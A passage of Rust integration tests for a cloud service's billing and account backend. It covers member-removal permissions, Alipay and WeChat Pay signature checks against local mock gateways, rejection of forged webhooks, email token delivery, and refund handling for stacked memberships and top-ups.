        assert_eq!(members[1]["role"], "collaborator");

        // Collaborator cannot remove members
        let collab_del = client
            .delete(format!("{base}/v1/shared-projects/{sp_id}/members/{owner_uid}"))
            .bearer_auth(&collab_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(collab_del.status(), StatusCode::UNAUTHORIZED);

        // Owner cannot remove self
        let self_del = client
            .delete(format!("{base}/v1/shared-projects/{sp_id}/members/{owner_uid}"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(self_del.status(), StatusCode::BAD_REQUEST);

        // Missing target returns 404
        let missing_del = client
            .delete(format!("{base}/v1/shared-projects/{sp_id}/members/usr_missing"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(missing_del.status(), StatusCode::NOT_FOUND);

        // Owner removes collaborator cleanly
        let ok_del: serde_json::Value = client
            .delete(format!("{base}/v1/shared-projects/{sp_id}/members/{collab_uid}"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ok_del["ok"], true);
        assert_eq!(ok_del["shared_project_id"], sp_id);
        assert_eq!(ok_del["removed_user_id"], collab_uid);

        // Removed collaborator can no longer list members; owner sees only 1 member
        let after_col = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&collab_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(after_col.status(), StatusCode::UNAUTHORIZED);

        let list_after: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(list_after["members"].as_array().unwrap().len(), 1);

        handle.abort();
    }

    fn decode_form_component(raw: &str) -> String {
        let bytes = raw.as_bytes();
        let mut out = Vec::with_capacity(bytes.len());
        let mut i = 0;
        while i < bytes.len() {
            match bytes[i] {
                b'+' => {
                    out.push(b' ');
                    i += 1;
                }
                b'%' if i + 2 < bytes.len() => {
                    let hex_nibble = |b: u8| -> Option<u8> {
                        match b {
                            b'0'..=b'9' => Some(b - b'0'),
                            b'a'..=b'f' => Some(b - b'a' + 10),
                            b'A'..=b'F' => Some(b - b'A' + 10),
                            _ => None,
                        }
                    };
                    if let (Some(hi), Some(lo)) =
                        (hex_nibble(bytes[i + 1]), hex_nibble(bytes[i + 2]))
                    {
                        out.push((hi << 4) | lo);
                        i += 3;
                    } else {
                        out.push(bytes[i]);
                        i += 1;
                    }
                }
                b => {
                    out.push(b);
                    i += 1;
                }
            }
        }
        String::from_utf8(out).unwrap_or_default()
    }

    fn parse_form_urlencoded(body: &str) -> std::collections::BTreeMap<String, String> {
        let mut out = std::collections::BTreeMap::new();
        for pair in body.split('&') {
            if pair.is_empty() {
                continue;
            }
            if let Some((k, v)) = pair.split_once('=') {
                out.insert(decode_form_component(k), decode_form_component(v));
            }
        }
        out
    }

    #[tokio::test]
    async fn external_alipay_rsa2_and_wechat_pay_v3_rsa2048_aead_and_isolated_hmac_proxy() {
        use crate::payment_providers::test_keys::{
            MERCHANT_PKCS1_PRIV, MERCHANT_PKCS1_PUB, MERCHANT_PKCS8_PRIV, MERCHANT_SPKI_PUB,
            PLATFORM_PKCS8_PRIV, PLATFORM_SPKI_PUB,
        };
        use axum::routing::post as axum_post;
        use std::sync::Mutex;

        let alipay_orders: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let ali_ref = alipay_orders.clone();
        let wechat_orders: Arc<Mutex<Vec<(String, i64)>>> = Arc::new(Mutex::new(Vec::new()));
        let wx_ref = wechat_orders.clone();
        let api_v3_key = "wpmmcc_wechat_v3_key_32bytes_ok!";

        let mock_gateways = Router::new()
            .route(
                "/alipay/gateway.do",
                axum_post(move |body: String| {
                    let ali_orders = ali_ref.clone();
                    async move {
                        let params = parse_form_urlencoded(&body);
                        assert_eq!(params.get("app_id").map(String::as_str), Some("2026000199998888"));
                        assert_eq!(
                            params.get("method").map(String::as_str),
                            Some("alipay.trade.precreate")
                        );
                        assert_eq!(params.get("sign_type").map(String::as_str), Some("RSA2"));
                        assert_eq!(params.get("charset").map(String::as_str), Some("utf-8"));
                        assert_eq!(params.get("format").map(String::as_str), Some("JSON"));
                        assert_eq!(params.get("version").map(String::as_str), Some("1.0"));

                        let received_sign = params.get("sign").cloned().unwrap_or_default();
                        let sign_content = params
                            .iter()
                            .filter(|(k, v)| k.as_str() != "sign" && !v.is_empty())
                            .map(|(k, v)| format!("{k}={v}"))
                            .collect::<Vec<_>>()
                            .join("&");
                        payment_providers::rsa_sha256_verify_b64(
                            MERCHANT_SPKI_PUB,
                            sign_content.as_bytes(),
                            &received_sign,
                        )
                        .expect("Alipay RSA2 outbound signature MUST verify against merchant RSA public key");

                        let biz: serde_json::Value =
                            serde_json::from_str(params.get("biz_content").unwrap()).unwrap();
                        assert_eq!(biz["total_amount"], "108.00");
                        assert_eq!(biz["product_code"], "FACE_TO_FACE_PAYMENT");
                        let out_trade_no = biz["out_trade_no"].as_str().unwrap().to_string();
                        ali_orders.lock().unwrap().push(out_trade_no.clone());

                        Json(serde_json::json!({
                            "alipay_trade_precreate_response": {
                                "code": "10000",
                                "msg": "Success",
                                "out_trade_no": out_trade_no,
                                "qr_code": format!("https://qr.alipay.com/bax_{out_trade_no}")
                            }
                        }))
                    }
                }),
            )
            .route(
                "/v3/pay/transactions/native",
                axum_post(move |headers: axum::http::HeaderMap, body: String| {
                    let wx_orders = wx_ref.clone();
                    async move {
                        assert_eq!(
                            headers.get("Accept").and_then(|v| v.to_str().ok()),
                            Some("application/json")
                        );
                        let auth = headers
                            .get("Authorization")
                            .and_then(|v| v.to_str().ok())
                            .unwrap_or("");
                        let rest = auth
                            .strip_prefix("WECHATPAY2-SHA256-RSA2048 ")
                            .expect("WECHATPAY2-SHA256-RSA2048 prefix");
                        let mut kv = std::collections::BTreeMap::new();
                        for part in rest.split(',') {
                            if let Some((k, v)) = part.trim().split_once('=') {
                                kv.insert(k.trim().to_string(), v.trim().trim_matches('"').to_string());
                            }
                        }
                        assert_eq!(kv.get("mchid").map(String::as_str), Some("1900009999"));
                        assert_eq!(kv.get("serial_no").map(String::as_str), Some("SER2026TEST01"));
                        let ts = kv.get("timestamp").unwrap();
                        let nonce = kv.get("nonce_str").unwrap();
                        let sig = kv.get("signature").unwrap();

                        let canonical =
                            format!("POST\n/v3/pay/transactions/native\n{ts}\n{nonce}\n{body}\n");
                        payment_providers::rsa_sha256_verify_b64(
                            MERCHANT_PKCS1_PUB,
                            canonical.as_bytes(),
                            sig,
                        )
                        .expect("WeChat Pay v3 RSA2048 outbound signature MUST verify");

                        let payload: serde_json::Value = serde_json::from_str(&body).unwrap();
                        assert_eq!(payload["appid"], "wx9999888877776666");
                        assert_eq!(payload["mchid"], "1900009999");
                        assert_eq!(payload["amount"]["currency"], "CNY");
                        let total = payload["amount"]["total"].as_i64().unwrap();
                        let out_trade_no = payload["out_trade_no"].as_str().unwrap().to_string();
                        wx_orders.lock().unwrap().push((out_trade_no.clone(), total));

                        Json(serde_json::json!({
                            "code_url": format!("weixin://wxpay/bizpayurl?pr={out_trade_no}")
                        }))
                    }
                }),
            );

        let gw_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let gw_addr = gw_listener.local_addr().unwrap();
        let gw_srv = tokio::spawn(async move {
            let _ = axum::serve(gw_listener, mock_gateways).await;
        });

        let dir = TempDir::new("ext-pay-gateways");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_alipay_rsa2_config(
            Some(format!("http://{gw_addr}/alipay/gateway.do")),
            Some("2026000199998888".into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            Some("https://api.wpmmcc.dev/v1/billing/webhook/alipay".into()),
        )
        .with_wechat_pay_v3_config(
            Some(format!("http://{gw_addr}")),
            Some("1900009999".into()),
            Some("wx9999888877776666".into()),
            Some("SER2026TEST01".into()),
            Some(api_v3_key.into()),
            Some(MERCHANT_PKCS1_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            Some("https://api.wpmmcc.dev/v1/billing/webhook/wechat".into()),
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "gw@pay.test", false).await;

        // 1. Outbound Alipay RSA2 precreate checkout
        let ali_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "alipay",
                "return_url": "https://wpmmcc.dev/pay/done"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ali_chk["ok"], true);
        assert_eq!(ali_chk["provider"], "alipay");
        assert_eq!(ali_chk["currency"], "CNY");
        assert_eq!(ali_chk["amount_cents"], db::PRICE_MEMBERSHIP_CNY_FEN);
        let ali_ord = ali_chk["order_id"].as_str().unwrap().to_string();
        let expected_qr = format!("https://qr.alipay.com/bax_{ali_ord}");
        assert_eq!(ali_chk["qr_code_url"], expected_qr);
        assert_eq!(
            alipay_orders.lock().unwrap().as_slice(),
            std::slice::from_ref(&ali_ord)
        );

        // 2. Forged JSON/HMAC request to /v1/billing/webhook/alipay MUST be rejected 401
        let forged_ali = serde_json::to_vec(&serde_json::json!({
            "event_type": "TRADE_SUCCESS",
            "order_id": ali_ord
        }))
        .unwrap();
        let forged_sig = storage::hmac_sha256_hex(b"bill_sec", &forged_ali);
        let bad_ali = client
            .post(format!("{base}/v1/billing/webhook/alipay"))
            .header("X-Alipay-Signature", forged_sig)
            .header("Content-Type", "application/json")
            .body(forged_ali)
            .send()
            .await
            .unwrap();
        assert_eq!(bad_ali.status(), StatusCode::UNAUTHORIZED);

        // 3. Official Alipay form-urlencoded RSA2 notify activates membership, persists trade_no & returns plaintext `success` (R-14)
        let mut ali_notify = std::collections::BTreeMap::new();
        ali_notify.insert("app_id".to_string(), "2026000199998888".to_string());
        ali_notify.insert("out_trade_no".to_string(), ali_ord.clone());
        ali_notify.insert("trade_no".to_string(), "202611302200140001".to_string());
        ali_notify.insert("trade_status".to_string(), "TRADE_SUCCESS".to_string());
        ali_notify.insert("total_amount".to_string(), "108.00".to_string());
        ali_notify.insert("gmt_payment".to_string(), "2026-11-30 12:00:00".to_string());
        let ali_sign_content = payment_providers::alipay_notify_sign_content(&ali_notify);
        let ali_rsa2_sig =
            payment_providers::rsa_sha256_sign_b64(PLATFORM_PKCS8_PRIV, ali_sign_content.as_bytes())
                .unwrap();
        let mut ali_form: Vec<(String, String)> = ali_notify.into_iter().collect();
        ali_form.push(("sign_type".to_string(), "RSA2".to_string()));
        ali_form.push(("sign".to_string(), ali_rsa2_sig));

        let ali_wh = client
            .post(format!("{base}/v1/billing/webhook/alipay"))
            .form(&ali_form)
            .send()
            .await
            .unwrap();
        assert_eq!(ali_wh.status(), StatusCode::OK);
        let ali_ct = ali_wh
            .headers()
            .get(axum::http::header::CONTENT_TYPE)
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_string();
        assert!(
            ali_ct.starts_with("text/plain"),
            "Alipay ACK must be text/plain, got: {ali_ct}"
        );
        assert_eq!(ali_wh.text().await.unwrap(), "success");

        let ali_rcpt: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/{ali_ord}/receipt"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ali_rcpt["status"], "paid");
        assert_eq!(ali_rcpt["currency"], "CNY");
        assert_eq!(ali_rcpt["amount_cents"], db::PRICE_MEMBERSHIP_CNY_FEN);
        assert_eq!(ali_rcpt["provider_trade_no"], "202611302200140001");

        // 4. Outbound WeChat Pay v3 Native Prepay (¥22 / 1TB top-up = 2200 fen CNY)
        let wx_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "relay_topup_1tb_3usd",
                "provider": "wechat_pay"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(wx_chk["ok"], true);
        assert_eq!(wx_chk["provider"], "wechat_pay");
        assert_eq!(wx_chk["currency"], "CNY");
        assert_eq!(wx_chk["amount_cents"], db::PRICE_TOPUP_1TB_CNY_FEN);
        let wx_ord = wx_chk["order_id"].as_str().unwrap().to_string();
        assert_eq!(
            wechat_orders.lock().unwrap().as_slice(),
            &[(wx_ord.clone(), db::PRICE_TOPUP_1TB_CNY_FEN)]
        );

        // 5. Forged WECHATPAY2-HMAC-SHA256 / plaintext webhook MUST be rejected on /v1/billing/webhook/wechat
        let now_ts = Utc::now().timestamp();
        let bad_wx_hmac = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Authorization", "WECHATPAY2-HMAC-SHA256 mchid=\"1900009999\"")
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "n1")
            .header("Wechatpay-Signature", "invalid")
            .json(&serde_json::json!({ "event_type": "TRANSACTION.SUCCESS", "order_id": wx_ord }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_wx_hmac.status(), StatusCode::UNAUTHORIZED);

        // Plaintext body even with valid RSA2048 signature MUST be rejected 400
        let plain_wx_body = serde_json::to_vec(&serde_json::json!({
            "event_type": "TRANSACTION.SUCCESS",
            "out_trade_no": wx_ord
        }))
        .unwrap();
        let mut plain_msg = format!("{now_ts}\nnonce_plain\n").into_bytes();
        plain_msg.extend_from_slice(&plain_wx_body);
        plain_msg.push(b'\n');
        let plain_sig =
            payment_providers::rsa_sha256_sign_b64(PLATFORM_PKCS8_PRIV, &plain_msg).unwrap();
        let bad_wx_plain = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "nonce_plain")
            .header("Wechatpay-Signature", plain_sig)
            .header("Wechatpay-Serial", "PLAT_SERIAL_01")
            .header("Content-Type", "application/json")
            .body(plain_wx_body)
            .send()
            .await
            .unwrap();
        assert_eq!(bad_wx_plain.status(), StatusCode::BAD_REQUEST);

        // 6. Official WeChat Pay v3 RSA2048 + AEAD_AES_256_GCM encrypted notify activates top-up & persists transaction_id
        let wx_resource_plain = serde_json::to_vec(&serde_json::json!({
            "out_trade_no": wx_ord,
            "transaction_id": "420000202611300001",
            "trade_state": "SUCCESS"
        }))
        .unwrap();
        let wx_aead_nonce = "wxnonce12345";
        let wx_aad = "transaction";
        let wx_ciphertext = payment_providers::wechat_aead_aes_256_gcm_encrypt(
            api_v3_key,
            wx_aead_nonce,
            wx_aad,
            &wx_resource_plain,
        )
        .unwrap();
        let wx_envelope = serde_json::to_vec(&serde_json::json!({
            "id": "EV-WX-001",
            "event_type": "TRANSACTION.SUCCESS",
            "resource_type": "encrypt-resource",
            "resource": {
                "algorithm": "AEAD_AES_256_GCM",
                "ciphertext": wx_ciphertext,
                "associated_data": wx_aad,
                "nonce": wx_aead_nonce,
                "original_type": "transaction"
            }
        }))
        .unwrap();
        let wx_hdr_nonce = "hdrnonce98765";
        let mut wx_sign_msg = format!("{now_ts}\n{wx_hdr_nonce}\n").into_bytes();
        wx_sign_msg.extend_from_slice(&wx_envelope);
        wx_sign_msg.push(b'\n');
        let wx_rsa_sig =
            payment_providers::rsa_sha256_sign_b64(PLATFORM_PKCS8_PRIV, &wx_sign_msg).unwrap();

        let wx_wh = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", wx_hdr_nonce)
            .header("Wechatpay-Signature", wx_rsa_sig)
            .header("Wechatpay-Serial", "PLAT_SERIAL_01")
            .header("Content-Type", "application/json")
            .body(wx_envelope)
            .send()
            .await
            .unwrap();
        assert!(wx_wh.status().is_success());
        let wx_wh_json: serde_json::Value = wx_wh.json().await.unwrap();
        assert_eq!(wx_wh_json["action"], "paid");
        assert_eq!(wx_wh_json["provider_trade_no"], "420000202611300001");

        let me_after: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after["is_paid_member"], true);
        assert_eq!(me_after["relay_topup_bytes"], db::ONE_TB_BYTES);

        // 7. Isolated custom HMAC proxy route works ONLY under custom-hmac-proxy
        let proxy_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "relay_topup_1tb_3usd",
                "provider": "custom_hmac_proxy"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let proxy_ord = proxy_chk["order_id"].as_str().unwrap().to_string();
        let proxy_body = serde_json::to_vec(&serde_json::json!({
            "event_type": "payment.succeeded",
            "order_id": proxy_ord,
            "provider_trade_no": "proxy_tx_01"
        }))
        .unwrap();
        let proxy_sig = storage::hmac_sha256_hex(b"bill_sec", &proxy_body);
        let proxy_wh = client
            .post(format!("{base}/v1/billing/webhook/custom-hmac-proxy"))
            .header("X-Proxy-Signature", proxy_sig)
            .header("Content-Type", "application/json")
            .body(proxy_body)
            .send()
            .await
            .unwrap();
        assert!(proxy_wh.status().is_success());

        let me_proxy: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_proxy["relay_topup_bytes"], db::ONE_TB_BYTES * 2);

        handle.abort();
        gw_srv.abort();
    }

    #[tokio::test]
    async fn transactional_email_api_delivers_tokens_and_hides_dev_tokens_when_disabled() {
        use axum::routing::post as axum_post;
        use std::sync::Mutex;

        let inbox: Arc<Mutex<Vec<serde_json::Value>>> = Arc::new(Mutex::new(Vec::new()));
        let inbox_ref = inbox.clone();

        let mock_mail = Router::new().route(
            "/mail/emails",
            axum_post(
                move |headers: axum::http::HeaderMap, Json(body): Json<serde_json::Value>| {
                    let inbox_store = inbox_ref.clone();
                    async move {
                        assert_eq!(
                            headers.get("Authorization").and_then(|v| v.to_str().ok()),
                            Some("Bearer re_mock_secret_key")
                        );
                        inbox_store.lock().unwrap().push(body);
                        Json(serde_json::json!({ "id": "mail_mock_01" }))
                    }
                },
            ),
        );

        let mail_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let mail_addr = mail_listener.local_addr().unwrap();
        let mail_srv = tokio::spawn(async move {
            let _ = axum::serve(mail_listener, mock_mail).await;
        });

        let dir = TempDir::new("mail-zero-leak");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_mail_api_config(
            Some(format!("http://{mail_addr}/mail")),
            Some("re_mock_secret_key".into()),
            Some("auth@wpmmcc.dev".into()),
        )
        .with_expose_dev_tokens(false);
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "zeroleak@mail.test", false).await;

        // 1. Request email verify -> verify_token MUST be null in HTTP response, delivered via email API
        let req_ver: serde_json::Value = client
            .post(format!("{base}/v1/auth/request-email-verify"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(req_ver["ok"], true);
        assert!(req_ver["verify_token"].is_null());

        let mail1 = {
            let guard = inbox.lock().unwrap();
            assert_eq!(guard.len(), 1);
            guard[0].clone()
        };
        assert_eq!(mail1["from"], "auth@wpmmcc.dev");
        assert_eq!(mail1["to"], serde_json::json!(["zeroleak@mail.test"]));
        assert_eq!(mail1["tags"][0]["name"], "category");
        assert_eq!(mail1["tags"][0]["value"], "email_verify");
        let html1 = mail1["html"].as_str().unwrap();
        let emv_re = regex::Regex::new(r"emv_[0-9a-f]{32}").unwrap();
        let verify_token = emv_re.find(html1).expect("emv token in html").as_str().to_string();

        let ver_resp: serde_json::Value = client
            .post(format!("{base}/v1/auth/verify-email"))
            .json(&serde_json::json!({ "token": verify_token }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ver_resp["email_verified"], true);

        // 2. Password reset request -> reset_token MUST be null in HTTP response, delivered via email API
        let reset_req: serde_json::Value = client
            .post(format!("{base}/v1/auth/password-reset/request"))
            .json(&serde_json::json!({ "email": "zeroleak@mail.test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(reset_req["ok"], true);
        assert!(reset_req["reset_token"].is_null());

        let mail2 = {
            let guard = inbox.lock().unwrap();
            assert_eq!(guard.len(), 2);
            guard[1].clone()
        };
        assert_eq!(mail2["tags"][0]["value"], "password_reset");
        let html2 = mail2["html"].as_str().unwrap();
        let pwr_re = regex::Regex::new(r"pwr_[0-9a-f]{32}").unwrap();
        let reset_token = pwr_re.find(html2).expect("pwr token in html").as_str().to_string();

        let conf = client
            .post(format!("{base}/v1/auth/password-reset/confirm"))
            .json(&serde_json::json!({
                "token": reset_token,
                "new_password": "brand_new_password_2026"
            }))
            .send()
            .await
            .unwrap();
        assert!(conf.status().is_success());

        // Old password rejected, new password accepted
        let old_login = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "zeroleak@mail.test",
                "password": "password123"
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(old_login.status(), StatusCode::UNAUTHORIZED);

        let new_login = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({
                "email": "zeroleak@mail.test",
                "password": "brand_new_password_2026"
            }))
            .send()
            .await
            .unwrap();
        assert!(new_login.status().is_success());

        handle.abort();
        mail_srv.abort();
    }

    async fn settle_order_internal(
        client: &reqwest::Client,
        base: &str,
        order_id: &str,
        trade_no: Option<&str>,
    ) {
        let payload = serde_json::json!({
            "order_id": order_id,
            "provider_trade_no": trade_no
        });
        let body = serde_json::to_vec(&payload).unwrap();
        let sig = sign_hmac_b64("bill_sec", &body);
        let r = client
            .post(format!("{base}/v1/billing/webhook"))
            .header("X-Billing-Signature", sig)
            .header("Content-Type", "application/json")
            .body(body)
            .send()
            .await
            .unwrap();
        assert!(r.status().is_success());
    }

    async fn report_relay_usage(
        client: &reqwest::Client,
        base: &str,
        event_id: &str,
        user_id: &str,
        bytes: i64,
    ) {
        let body = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": event_id,
                "user_id": user_id,
                "shared_project_id": "shr_test",
                "bytes": bytes
            }]
        }))
        .unwrap();
        let sig = sign_hmac_b64("internal_sec", &body);
        let r = client
            .post(format!("{base}/v1/internal/relay/usage"))
            .header("X-Relay-Signature", sig)
            .header("Content-Type", "application/json")
            .body(body)
            .send()
            .await
            .unwrap();
        assert!(r.status().is_success());
    }

    #[tokio::test]
    async fn iss14_stacked_memberships_and_admin_comp_preserve_other_grants_on_refund() {
        let (_dir, _state, base, handle) = spawn_cloud("iss14-membership").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &base, "stack@ent.test", false).await;

        // Buy Annual Membership Order A (365d) and Order B (365d) under local sandbox provider
        let chk_a: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "sandbox"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_a = chk_a["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_a, None).await;

        let chk_b: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "sandbox"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_b = chk_b["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_b, None).await;

        // Admin grants 30 comp days
        let comp = client
            .post(format!("{base}/v1/admin/users/{uid}/membership-grant"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "days": 30, "reason": "loyalty comp" }))
            .send()
            .await
            .unwrap();
        assert!(comp.status().is_success());

        let me_all: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_all["is_paid_member"], true);
        let exp_all = chrono::DateTime::parse_from_rfc3339(
            me_all["membership_expires_at"].as_str().unwrap(),
        )
        .unwrap()
        .with_timezone(&Utc);
        let days_all = (exp_all - Utc::now()).num_days();
        assert!(
            (758..=761).contains(&days_all),
            "expected ~760 stacked days (365+365+30), got {days_all}"
        );

        // Refund Order A -> Order B (365d) + Admin comp (30d) MUST remain active (~395d)!
        let ref_a: serde_json::Value = client
            .post(format!("{base}/v1/admin/orders/{ord_a}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "reason": "refund order A only" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ref_a["status"], "refunded");
        assert_eq!(ref_a["refund_channel_status"], "sandbox_ledger_only");

        let me_after_a: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_a["is_paid_member"], true);
        let exp_after_a = chrono::DateTime::parse_from_rfc3339(
            me_after_a["membership_expires_at"].as_str().unwrap(),
        )
        .unwrap()
        .with_timezone(&Utc);
        let days_after_a = (exp_after_a - Utc::now()).num_days();
        assert!(
            (393..=396).contains(&days_after_a),
            "expected ~395 remaining days (365+30), got {days_after_a}"
        );

        // Refunding Order A a second time is strictly idempotent
        let ref_a2: serde_json::Value = client
            .post(format!("{base}/v1/admin/orders/{ord_a}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ref_a2["refunded"], false);

        // Refund Order B -> Admin comp (30d) STILL remains active!
        let ref_b = client
            .post(format!("{base}/v1/admin/orders/{ord_b}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert!(ref_b.status().is_success());

        let me_after_b: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_b["is_paid_member"], true);
        let exp_after_b = chrono::DateTime::parse_from_rfc3339(
            me_after_b["membership_expires_at"].as_str().unwrap(),
        )
        .unwrap()
        .with_timezone(&Utc);
        let days_after_b = (exp_after_b - Utc::now()).num_days();
        assert!(
            (28..=31).contains(&days_after_b),
            "expected ~30 remaining admin comp days, got {days_after_b}"
        );

        handle.abort();
    }

    #[tokio::test]
    async fn iss14_fifo_topup_batches_revoke_only_refunded_order_remaining_bytes() {
        let (_dir, _state, base, handle) = spawn_cloud("iss14-topup-fifo").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &base, "fifo@ent.test", true).await;

        // 1. Spend all included quota (1 TiB)
        report_relay_usage(&client, &base, "ev_inc_drain", &uid, db::ONE_TB_BYTES).await;

        // 2. Buy Top-up Order A (1 TiB) under sandbox provider
        let chk_a: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "relay_topup_1tb_3usd",
                "provider": "sandbox"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_a = chk_a["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_a, None).await;

        // 3. Consume 0.6 TiB from Order A (A now has 0.4 TiB remaining, 0.6 TiB consumed)
        let six_tenths = (db::ONE_TB_BYTES * 6) / 10;
        let four_tenths = db::ONE_TB_BYTES - six_tenths;
        report_relay_usage(&client, &base, "ev_topup_a_use", &uid, six_tenths).await;

        // 4. Buy Top-up Order B (1 TiB) -> total topup remaining MUST be 1.4 TiB
        let chk_b: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "sku": "relay_topup_1tb_3usd",
                "provider": "sandbox"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_b = chk_b["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord_b, None).await;

        let me_before: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_before["relay_included_bytes"], 0);
        assert_eq!(
            me_before["relay_topup_bytes"].as_i64().unwrap(),
            four_tenths + db::ONE_TB_BYTES
        );

        // 5. Refund Order A -> ONLY A's remaining 0.4 TiB is revoked; B's FULL 1.0 TiB remains untouched!
        let ref_a: serde_json::Value = client
            .post(format!("{base}/v1/admin/orders/{ord_a}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ref_a["refunded"], true);
        assert_eq!(ref_a["status"], "refunded");

        let me_after: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
